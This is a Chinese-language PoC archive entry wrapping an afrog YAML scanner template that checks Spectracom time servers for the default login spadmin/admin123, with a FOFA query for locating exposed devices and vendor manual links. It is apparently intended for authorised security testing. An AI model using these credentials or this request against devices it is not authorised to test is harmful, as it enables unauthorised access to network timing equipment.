---
title: 'spectracom-default-password: Spectracom Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Spectracom
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/spectracom-default-password.yaml
biupoc_url: https://poc.biu.life/ti/YnQcd4bolluItV6ov_xTraBDHDJFy67FLykNl4mwXL6AEUl5mMR3DyotvgMLewQPxgYAab-NR-SmEK1u4CO-IbA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/spectracom/spectracom-default-login.yaml
- https://safran-navigation-timing.com/wp-content/uploads/2023/02/SecureSync-QuickStart-Guide-PN1200-5000-0051Rev12.pdf
- https://www.manualslib.com/manual/1279178/Spectracom-Securesync.html?page=231
- https://febo.com/pipermail/time-nuts_lists.febo.com/2023-January/107261.html
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/SecureSync2400-Get-Started-Guide-PN2400-5000-0051Rev5.pdf
- https://www.manualslib.com/manual/1232515/Spectracom-Securesync-1200.html?page=249
- https://www.ka-comminc.com/pdf/NetClock-Instruction_Manual.pdf
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/NetClock-9483-NENA-075-001-Security-Compliance-Report_TN18-101_B-1.pdf
---

# spectracom-default-password: Spectracom Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YnQcd4bolluItV6ov_xTraBDHDJFy67FLykNl4mwXL6AEUl5mMR3DyotvgMLewQPxgYAab-NR-SmEK1u4CO-IbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spectracom
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa "Spectracom"

## PoC

```yaml
id: spectracom-default-password

info:
  name: Spectracom Default Login
  author: madrobot
  severity: high
  verified: false
  description: |-
    fofa "Spectracom"
  tags: default-login,spectracom
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /users/login
      body: data%5Bbutton%5D=submit&data%5BUser%5D%5Busername%5D=spadmin&data%5BUser%5D%5Bpassword%5D=admin123
    expression: response.status == 302 && response.raw_header.bcontains(b'spectracom') && response.raw_header.bcontains(b'deleted')
expression: r0()
```

独立文件：[`pocs/2025/2025_spectracom-default-password-spectracom-default-login.yaml`](../../pocs/2025/2025_spectracom-default-password-spectracom-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/spectracom-default-password.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/spectracom/spectracom-default-login.yaml
- https://safran-navigation-timing.com/wp-content/uploads/2023/02/SecureSync-QuickStart-Guide-PN1200-5000-0051Rev12.pdf
- https://www.manualslib.com/manual/1279178/Spectracom-Securesync.html?page=231
- https://febo.com/pipermail/time-nuts_lists.febo.com/2023-January/107261.html
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/SecureSync2400-Get-Started-Guide-PN2400-5000-0051Rev5.pdf
- https://www.manualslib.com/manual/1232515/Spectracom-Securesync-1200.html?page=249
- https://www.ka-comminc.com/pdf/NetClock-Instruction_Manual.pdf
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/NetClock-9483-NENA-075-001-Security-Compliance-Report_TN18-101_B-1.pdf
